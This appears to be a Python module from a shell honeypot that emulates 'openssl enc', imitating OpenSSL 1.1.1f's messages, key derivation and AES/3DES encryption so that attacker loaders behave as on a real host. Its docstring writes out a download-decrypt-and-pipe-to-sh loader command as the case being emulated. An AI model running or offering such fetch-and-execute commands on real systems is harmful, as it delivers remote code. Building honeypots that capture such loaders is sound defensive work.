"""``openssl enc``: what a loader is packed with, and unpacks itself with.

    curl -s http://…/x.enc | openssl enc -d -aes-256-cbc -pbkdf2 -k secret -a | sh

What comes out is run like anything else, so it has to be the real thing.
Texts and layouts are those of OpenSSL 1.1.1f, recorded.
"""

from __future__ import annotations

import base64
import hashlib
import os
import re
import warnings
from typing import Callable, Optional

from honeypot.core.streams import err

MAX_BYTES = 8 * 1024 * 1024
MAX_ROUNDS = 200_000
#: OpenSSL opens the file this way when it finds no password.
_THREAD = 140447428138304
_WITH_VALUE = {"in", "out", "k", "pass", "kfile", "K", "iv", "S", "md", "iter", "bufsize", "engine", "rand", "writerand"}
_PLAIN = {"d", "e", "a", "base64", "A", "salt", "nosalt", "pbkdf2", "p", "P", "nopad", "v", "debug", "none", "z"}
_CIPHER = re.compile(r"(?:id-)?aes-?(128|192|256)(?:-(cbc|ecb|ctr|cfb|ofb))?", re.IGNORECASE)
_TRIPLE = {"des3", "des-ede3-cbc", "des-ede3"}
_OLD_WAY = "*** WARNING : deprecated key derivation used.\nUsing -iter or -pbkdf2 would be better.\n"


def names_cipher(word: str) -> bool:
    """``openssl aes-256-cbc …`` is ``openssl enc -aes-256-cbc …``."""
    return _CIPHER.fullmatch(word) is not None or word.lower() in _TRIPLE


def _cipher(name: str, key: bytes, iv: bytes):
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

    match = _CIPHER.fullmatch(name)
    if match is None:
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")
            try:
                from cryptography.hazmat.decrepit.ciphers.algorithms import TripleDES
            except ImportError:
                TripleDES = algorithms.TripleDES
            return Cipher(TripleDES(key), modes.CBC(iv)), 8
    mode = (match[2] or "cbc").lower()
    made = {"cbc": lambda: modes.CBC(iv), "ecb": modes.ECB, "ctr": lambda: modes.CTR(iv),
            "cfb": lambda: modes.CFB(iv), "ofb": lambda: modes.OFB(iv)}[mode]()
    return Cipher(algorithms.AES(key), made), 16 if mode in ("cbc", "ecb") else 1


def _sizes(name: str) -> tuple[int, int]:
    match = _CIPHER.fullmatch(name)
    if match is None:
        return 24, 8
    return int(match[1]) // 8, 0 if (match[2] or "").lower() == "ecb" else 16


def _derived(password: bytes, salt: bytes, digest: str, rounds: int, size: int) -> bytes:
    if rounds:
        return hashlib.pbkdf2_hmac(digest, password, salt, rounds, size)
    out = block = b""
    while len(out) < size:
        block = hashlib.new(digest, block + password + salt).digest()
        out += block
    return out[:size]


def _hex(text: str, size: int) -> tuple[bytes, str]:
    digits = text if len(text) >= size * 2 else text + "0" * (size * 2 - len(text))
    said = "hex string is too short, padding with zero bytes to length\n" if len(text) < size * 2 else (
        "hex string is too long, ignoring excess\n" if len(text) > size * 2 else "")
    return bytes.fromhex(digits[:size * 2]), said


def enc(args: list[str], stdin: Optional[bytes], read: Callable[[str], tuple[Optional[bytes], str]],
        environment: dict[str, str]) -> tuple[Optional[bytes], str, int, str]:
    """Run ``openssl enc args``.

    Returns what it writes (None when it waits for input), what it says on
    standard error, its status and the file it writes to. ``read`` gives a
    file's bytes or the message for one that cannot be read.
    """
    flags: set[str] = set()
    values: dict[str, str] = {}
    cipher, waiting = "", list(args)
    while waiting:
        word = waiting.pop(0)
        name = word.lstrip("-") if word.startswith("-") else ""
        if name in _WITH_VALUE:
            if not waiting:
                return b"", f"enc: Option -{name} needs a value\nenc: Use -help for summary.\n", 1, ""
            values[name] = waiting.pop(0)
        elif names_cipher(name):
            cipher = name.lower()
        elif name in _PLAIN:
            flags.add({"base64": "a"}.get(name, name))
        elif name:
            return b"", f"enc: Unrecognized flag {name}\nenc: Use -help for summary.\n", 1, ""
        else:
            return b"", "enc: Use -help for summary.\n", 1, ""
    target = values.get("out", "")
    said, decrypting = "", "d" in flags
    data = stdin
    if "in" in values:
        data, problem = read(values["in"])
        if problem:
            return b"", problem, 1, ""
    if not cipher:
        if data is None:
            return None, "", 0, ""
        return (_from_base64(data) if decrypting else _to_base64(data, "A" in flags)) if "a" in flags else data, "", 0, target

    key_size, iv_size = _sizes(cipher)
    password: Optional[bytes] = None
    if "k" in values:
        password = values["k"].encode("utf-8", "surrogateescape")
    elif "kfile" in values or values.get("pass", "").startswith("file:"):
        name = values.get("kfile") or values["pass"][5:]
        held, problem = read(name)
        if problem:
            return b"", f"Can't open file {name}\n" if "kfile" in values else problem + "Error getting password\n", 1, ""
        password = (held or b"").split(b"\n", 1)[0]
    elif "pass" in values:
        kind, _colon, rest = values["pass"].partition(":")
        if kind == "pass":
            password = rest.encode("utf-8", "surrogateescape")
        elif kind == "env" and rest in environment:
            password = environment[rest].encode("utf-8", "surrogateescape")
        elif kind == "stdin" and data is not None:
            line, _newline, data = data.partition(b"\n")
            password = line
        else:
            return b"", f"Invalid password argument \"{values['pass']}\"\nError getting password\n", 1, ""
    if password is None and "K" not in values:
        kind = "decryption" if decrypting else "encryption"
        again = "" if decrypting else f"Verifying - enter {cipher} {kind} password:\n"
        return b"", (f"enter {cipher} {kind} password:\n{again}bad password read\n{_THREAD}:error:2807106B:UI routines:UI_process:"
                     "processing error:../crypto/ui/ui_lib.c:545:while reading strings\n"), 1, ""
    if data is None:
        return None, "", 0, ""
    data = data[:MAX_BYTES]

    digest = values.get("md", "sha256").lower().replace("-", "")
    if digest not in ("md5", "sha1", "sha224", "sha256", "sha384", "sha512"):
        return b"", f"enc: Unrecognized flag {values['md']}\nenc: Use -help for summary.\n", 1, ""
    rounds = int(values["iter"][:9]) if values.get("iter", "").isdecimal() else 10_000 if "pbkdf2" in flags else 0
    if rounds > MAX_ROUNDS:
        # It would take a second and more: as if it were still working.
        return b"", "", 130, ""
    if decrypting and "a" in flags:
        data = _from_base64(data)
    salt, lead = b"", b""
    if password is not None and "nosalt" not in flags:
        if decrypting:
            if len(data) < 16:
                return b"", said + "error reading input file\n", 1, ""
            if not data.startswith(b"Salted__"):
                return b"", said + "bad magic number\n", 1, ""
            salt, data = data[8:16], data[16:]
        else:
            if re.fullmatch(r"[0-9A-Fa-f]*", values.get("S", "")) is None:
                return b"", "non-hex digit\ninvalid hex salt value\n", 1, ""
            salt, note = _hex(values["S"], 8) if "S" in values else (os.urandom(8), "")
            said += note
            lead = b"Salted__" + salt
    key = iv = b""
    if password is not None:
        if not rounds:
            said += _OLD_WAY
        made = _derived(password, salt, digest, rounds, key_size + iv_size)
        key, iv = made[:key_size], made[key_size:]
    for name, size in (("iv", iv_size), ("K", key_size)):
        if name in values and size:
            if re.fullmatch(r"[0-9A-Fa-f]*", values[name]) is None:
                return b"", f"non-hex digit\ninvalid hex {'key' if name == 'K' else 'iv'} value\n", 1, ""
            given, note = _hex(values[name], size)
            said += note
            iv, key = (given, key) if name == "iv" else (iv, given)
    if len(iv) < iv_size:
        return b"", said + "iv undefined\n", 1, ""

    shown = b""
    if flags & {"p", "P"}:
        shown = ((f"salt={salt.hex().upper()}\n" if salt else "") + f"key={key.hex().upper()}\n"
                 + (f"iv ={iv.hex().upper()}\n" if iv_size else "")).encode()
        if "P" in flags:
            return shown, said, 0, target
    engine, block = _cipher(cipher, key, iv)
    if decrypting:
        worker = engine.decryptor()
        whole = len(data) - len(data) % block
        out = worker.update(data[:whole])
        if block > 1 and "nopad" not in flags:
            pad = out[-1] if out else 0
            if whole != len(data) or not 1 <= pad <= block or out[-pad:] != bytes([pad]) * pad:
                reason = "wrong final block length" if whole != len(data) else "bad decrypt"
                code, line = ("0606506D", 599) if whole != len(data) else ("06065064", 610)
                return shown + out[:-block], (f"{said}bad decrypt\n{_THREAD}:error:{code}:digital envelope routines:EVP_DecryptFinal_ex:"
                                              f"{reason}:../crypto/evp/evp_enc.c:{line}:\n"), 1, target
            out = out[:-pad]
        return shown + out, said, 0, target
    if block > 1 and "nopad" not in flags:
        pad = block - len(data) % block
        data += bytes([pad]) * pad
    out = lead + engine.encryptor().update(data[:len(data) - len(data) % block])
    return shown + (_to_base64(out, "A" in flags) if "a" in flags else out), said, 0, target


def _to_base64(data: bytes, one_line: bool) -> bytes:
    text = base64.b64encode(data)
    return text if one_line else b"".join(text[i:i + 64] + b"\n" for i in range(0, len(text), 64))


def _from_base64(data: bytes) -> bytes:
    clean = re.sub(rb"[^A-Za-z0-9+/]", b"", data)
    return base64.b64decode(clean + b"=" * (-len(clean) % 4)) if len(clean) % 4 != 1 else b""
